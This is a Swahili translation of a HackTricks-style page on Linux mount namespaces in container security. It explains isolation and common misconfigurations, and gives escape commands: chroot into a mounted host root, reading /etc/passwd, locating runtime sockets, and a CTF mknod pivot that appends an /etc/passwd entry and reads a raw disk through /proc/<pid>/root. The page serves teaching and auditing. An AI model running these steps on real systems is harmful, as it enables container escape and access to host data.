# <span class="translation-source-anchor" id="mount-namespace"></span>Nafasi ya mount

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Nafasi ya mount hudhibiti **jedwali la mount** ambalo mchakato huliona. Hiki ni mojawapo ya vipengele muhimu zaidi vya kutenga kontena, kwa sababu mfumo wa faili wa msingi, mount za bind, mount za tmpfs, mwonekano wa procfs, ufichuaji wa sysfs na mount nyingi saidizi maalum kwa mazingira ya utekelezaji huwasilishwa kupitia jedwali hilo la mount. Michakato miwili inaweza kufikia `/`, `/proc`, `/sys` au `/tmp`, lakini kile ambacho njia hizo huelekeza hutegemea nafasi ya mount ilimo.

Kwa mtazamo wa usalama wa kontena, nafasi ya mount mara nyingi ndiyo tofauti kati ya “huu ni mfumo wa faili wa programu uliotayarishwa vizuri” na “mchakato huu unaweza kuona au kuathiri moja kwa moja mfumo wa faili wa mwenyeji”. Ndiyo sababu mount za bind, ujazo wa `hostPath`, shughuli za mount zenye upendeleo wa juu, na ufichuaji unaoruhusu kuandika wa `/proc` au `/sys` vyote vinahusiana na nafasi hii.

## <span class="translation-source-anchor" id="operation"></span>Uendeshaji

Mazingira ya utekelezaji yanapozindua kontena, kwa kawaida huunda nafasi mpya ya mount, huandaa mfumo wa faili wa msingi wa kontena, huweka procfs na mifumo mingine saidizi ya faili inapohitajika, kisha kwa hiari huongeza mount za bind, mount za tmpfs, siri, ramani za usanidi au njia za mwenyeji. Mchakato huo unapokuwa unaendeshwa ndani ya nafasi hiyo, seti ya mount unazoziona kwa kiasi kikubwa hutenganishwa na mwonekano chaguomsingi wa mwenyeji. Mwenyeji bado anaweza kuona mfumo halisi wa faili ulio chini yake, lakini kontena huona toleo ambalo mazingira ya utekelezaji yamelikusanya kwa ajili yake.

Hili lina nguvu kwa sababu huruhusu kontena kuamini kuwa lina mfumo wake wa faili wa msingi, ingawa mwenyeji bado anasimamia kila kitu. Pia ni hatari kwa sababu mazingira ya utekelezaji yakifichua mount isiyo sahihi, mchakato hupata ghafla uwezo wa kuona rasilimali za mwenyeji ambazo huenda hazikukusudiwa kulindwa na modeli nyingine ya usalama.

## <span class="translation-source-anchor" id="lab"></span>Jaribio la maabara

Unaweza kuunda nafasi ya mount ya faragha kwa kutumia:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

Ukifungua ganda jingine nje ya nafasi hiyo na kukagua jedwali la mount, utaona kuwa mount ya tmpfs ipo ndani ya nafasi ya mount iliyotengwa pekee. Huu ni zoezi muhimu kwa sababu huonyesha kwamba utengaji wa mount si nadharia tu; kiini kinawasilisha jedwali tofauti la mount kwa mchakato.
Ukifungua ganda jingine nje ya nafasi hiyo na kukagua jedwali la mount, mount ya tmpfs itakuwepo ndani ya nafasi ya mount iliyotengwa pekee.

Ndani ya makontena, ulinganisho wa haraka ni:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

Mfano wa pili unaonyesha jinsi ilivyo rahisi kwa usanidi wa mazingira ya utekelezaji kutoboa pengo kubwa kwenye mpaka wa mfumo wa faili.

## <span class="translation-source-anchor" id="runtime-usage"></span>Matumizi ya runtime

Docker, Podman, mifumo inayotumia containerd na CRI-O zote hutegemea nafasi ya mount ya faragha kwa makontena ya kawaida. Kubernetes hutumia utaratibu huohuo kwa ujazo, siri zilizowasilishwa, ramani za usanidi na mount za `hostPath`. Mazingira ya Incus/LXC pia hutegemea sana nafasi za mount, hasa kwa sababu makontena ya mfumo mara nyingi hufichua mifumo ya faili iliyo pana zaidi na inayofanana zaidi na mashine kuliko makontena ya programu.

Hii inamaanisha kwamba unapochunguza tatizo la mfumo wa faili wa kontena, kwa kawaida huwa huchunguzi hitilafu ya Docker pekee. Unachunguza tatizo la nafasi ya majina ya mount na usanidi wa runtime, linalojitokeza kupitia jukwaa lolote lililoanzisha mzigo huo wa kazi.

## <span class="translation-source-anchor" id="misconfigurations"></span>Mipangilio Isiyo Sahihi

Kosa lililo wazi zaidi na hatari zaidi ni kufichua mfumo wa faili wa mzizi wa seva pangishi au njia nyingine nyeti ya seva pangishi kupitia mount ya bind, kwa mfano `-v /:/host` au `hostPath` inayoweza kuandikwa katika Kubernetes. Wakati huo, swali si tena "je, kontena linaweza kwa namna fulani kutoroka?" bali ni "ni kiasi gani cha maudhui muhimu ya seva pangishi ambacho tayari kinaonekana moja kwa moja na kinaweza kuandikwa?" Mount ya bind ya seva pangishi inayoweza kuandikwa mara nyingi hugeuza hatua zilizobaki za unyonyaji kuwa suala rahisi la kuweka faili, kuingia kwenye chroot, kurekebisha usanidi, au kutafuta soketi ya runtime.

Tatizo jingine la kawaida ni kufichua `/proc` au `/sys` ya seva pangishi kwa njia zinazopuuza mwonekano salama zaidi wa kontena. Mifumo hii ya faili si mount za data za kawaida; ni violesura vya kufikia hali ya kernel na michakato. Mzigo wa kazi ukifikia moja kwa moja matoleo ya seva pangishi, dhana nyingi za uimarishaji wa usalama wa kontena hazitumiki tena ipasavyo.

Ulinzi wa kusoma tu ni muhimu pia. Mfumo wa faili wa mzizi wa kusoma tu hauifanyi kontena kuwa salama kimiujiza, lakini huondoa nafasi kubwa ambayo mshambulizi angeweza kutumia kuweka maandalizi, na hufanya kudumisha ufikiaji, kuweka programu saidizi ya mfumo, na kuchezea usanidi kuwa vigumu zaidi. Kinyume chake, mfumo wa faili wa mzizi unaoweza kuandikwa au mount ya bind ya seva pangishi inayoweza kuandikwa humpa mshambulizi nafasi ya kuandaa hatua inayofuata.

## <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Nafasi ya majina ya mount inapotumiwa vibaya, washambuliaji kwa kawaida hufanya mojawapo ya mambo manne. Husoma **data ya seva pangishi** ambayo ilipaswa kubaki nje ya kontena. Hurekebisha **usanidi wa seva pangishi** kupitia mount za bind zinazoweza kuandikwa. Huongeza **mount au kuweka tena mount za rasilimali nyingine** ikiwa uwezo na seccomp vinaruhusu. Au hufikia **soketi zenye mamlaka makubwa na saraka za hali ya runtime** zinazowawezesha kuiomba yenyewe jukwaa la kontena liwape ufikiaji zaidi.

Ikiwa kontena tayari linaweza kuona mfumo wa faili wa seva pangishi, muundo wote wa usalama hubadilika mara moja.

Unaposhuku kuwa kuna mount ya bind ya seva pangishi, kwanza thibitisha ni nini kinapatikana na kama kinaweza kuandikwa:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

Ikiwa mfumo wa faili wa mzizi wa seva pangishi umewekwa kwa ruhusa ya kusoma na kuandika, ufikiaji wa moja kwa moja wa seva pangishi mara nyingi ni rahisi kama:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

Ikiwa lengo ni ufikiaji wa runtime wenye mamlaka badala ya kuingia moja kwa moja kwenye chroot, orodhesha soketi na hali ya runtime:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

Ikiwa `CAP_SYS_ADMIN` ipo, jaribu pia kuona kama mount mpya zinaweza kuundwa kutoka ndani ya kontena:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Mfano Kamili: Kuhama kwa `mknod` kwa Kutumia Shell Mbili

Njia mahususi zaidi ya matumizi mabaya hujitokeza wakati mtumiaji wa root wa kontena anaweza kuunda vifaa vya block, seva pangishi na kontena vinatumia utambulisho wa mtumiaji mmoja kwa namna inayofaa, na mshambulizi tayari ana ufikiaji wa kiwango cha chini kwenye seva pangishi. Katika hali hiyo, kontena linaweza kuunda nodi ya kifaa kama `/dev/sda`, na baadaye mtumiaji wa kiwango cha chini kwenye seva pangishi anaweza kuisoma kupitia `/proc/<pid>/root/` kwa mchakato wa kontena unaolingana.<sup>[[1]](#references)</sup>

Ndani ya kontena:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Kutoka kwa mwenyeji, ukiwa mtumiaji yuleyule asiye na mapendeleo baada ya kupata PID ya shell ya kontena:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

Somo muhimu si utafutaji halisi wa mfuatano wa CTF. Ni kwamba kufichuliwa kwa nafasi ya majina ya mount kupitia `/proc/<pid>/root/` kunaweza kumwezesha mtumiaji wa mwenyeji kutumia tena nodi za kifaa zilizoundwa na kontena, hata pale ambapo sera ya vifaa vya cgroup ilizuia matumizi ya moja kwa moja ndani ya kontena lenyewe.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Amri hizi zinaonyesha mwonekano wa mfumo wa faili ambamo mchakato wa sasa unaendesha. Lengo ni kubaini mount zilizotokana na mwenyeji, njia nyeti zinazoweza kuandikika, na chochote kinachoonekana kuwa pana zaidi ya mfumo wa kawaida wa faili wa mzizi wa kontena la programu.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Mambo ya kuzingatia hapa:

- Mount zilizofungwa kutoka kwa mwenyeji, hasa `/`, `/proc`, `/sys`, saraka za hali ya mazingira ya uendeshaji, au maeneo ya soketi, zinapaswa kujitokeza mara moja.
- Mount zisizotarajiwa za kusoma-na-kuandika kwa kawaida ni muhimu zaidi kuliko idadi kubwa ya mount saidizi za kusoma-tu.
- `mountinfo` mara nyingi ndiyo sehemu bora zaidi ya kuona ikiwa njia imetokana na mwenyeji au inaungwa mkono na overlay.

Ukaguzi huu hubainisha **ni rasilimali zipi zinazoonekana katika nafasi hii ya majina**, **zipi zimetokana na mwenyeji**, na **zipi zinaweza kuandikika au ni nyeti kwa usalama**.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kontena Zinapodanganya: Kutoroka kutoka Root na Kuvunja Utengaji wa Docker](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
